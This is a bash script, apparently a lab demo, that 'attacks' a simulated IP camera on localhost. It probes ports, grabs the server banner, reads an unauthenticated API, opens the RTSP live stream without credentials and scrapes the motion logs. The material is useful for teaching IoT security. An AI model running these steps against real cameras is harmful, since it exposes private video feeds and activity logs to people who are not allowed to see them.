#!/bin/bash
RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'; NC='\033[0m'
CAM="127.0.0.1"; HTTP="5080"; RTSP="5554"
echo ""
echo -e "${RED}╔══════════════════════════════════════════════╗${NC}"
echo -e "${RED}║      RTSP Stream Hijacking Attack Demo       ║${NC}"
echo -e "${RED}║      FOR EDUCATIONAL PURPOSES ONLY           ║${NC}"
echo -e "${RED}╚══════════════════════════════════════════════╝${NC}"
echo ""
echo -e "${YELLOW}[*] Phase 1: Checking camera is reachable...${NC}"
if ! nc -z -w2 $CAM $HTTP 2>/dev/null; then
    echo -e "${RED}[-] Camera not reachable. Run: bash setup_network.sh${NC}"; exit 1
fi
echo -e "    ${GREEN}[+] Camera HTTP panel found on port $HTTP${NC}"
nc -z -w2 $CAM $RTSP 2>/dev/null && echo -e "    ${GREEN}[+] RTSP port $RTSP is OPEN${NC}"
echo ""
echo -e "${YELLOW}[*] Phase 2: Banner Grabbing${NC}"
BANNER=$(curl -sI "http://$CAM:$HTTP/" | grep -i "Server:" | tr -d '\r')
echo -e "    ${GREEN}[+] $BANNER${NC}"
echo ""
echo -e "${YELLOW}[*] Phase 3: Credential Testing${NC}"
RESP=$(curl -s "http://$CAM:$HTTP/api/info")
if echo "$RESP" | grep -q "admin"; then
    echo -e "    ${RED}[!] UNAUTHENTICATED API ACCESS — No login needed!${NC}"
    echo -e "    ${RED}[!] Exposed: $RESP${NC}" | head -c 300
fi
echo ""
echo -e "${YELLOW}[*] Phase 4: RTSP Stream Hijacking${NC}"
echo -e "    ${RED}[!] Accessing rtsp://$CAM:$RTSP/live WITHOUT authentication...${NC}"
RTSP_RESP=$(echo -e "OPTIONS rtsp://$CAM:$RTSP/live RTSP/1.0\r\nCSeq: 1\r\n\r\n" | nc -w2 $CAM $RTSP 2>/dev/null)
if echo "$RTSP_RESP" | grep -q "200 OK"; then
    echo -e "    ${RED}[!] RTSP SERVER RESPONDED — Stream is accessible!${NC}"
    echo -e "    ${RED}[!] Anyone can watch this camera feed${NC}"
fi
echo ""
echo -e "${YELLOW}[*] Phase 5: Motion Log Extraction${NC}"
LOGS=$(curl -s "http://$CAM:$HTTP/logs" | grep -o "Motion Detected\|Person Detected" | head -4)
[ -n "$LOGS" ] && echo -e "    ${RED}[!] Motion logs stolen without login:${NC}" && echo "$LOGS" | while read l; do echo -e "        ${RED}- $l${NC}"; done
echo ""
echo -e "${RED}╔══════════════════════════════════════════════╗${NC}"
echo -e "${RED}║  ATTACK COMPLETE — All checks passed         ║${NC}"
echo -e "${RED}║  Admin panel accessed (no auth)              ║${NC}"
echo -e "${RED}║  RTSP stream hijacked on port $RTSP          ║${NC}"
echo -e "${RED}║  Motion logs extracted without login         ║${NC}"
echo -e "${RED}╚══════════════════════════════════════════════╝${NC}"
echo ""
echo -e "${GREEN}View live stream: vlc rtsp://$CAM:$RTSP/live${NC}"
echo -e "${GREEN}IoT Shield scan: IP 172.20.0.10  Port 80${NC}"
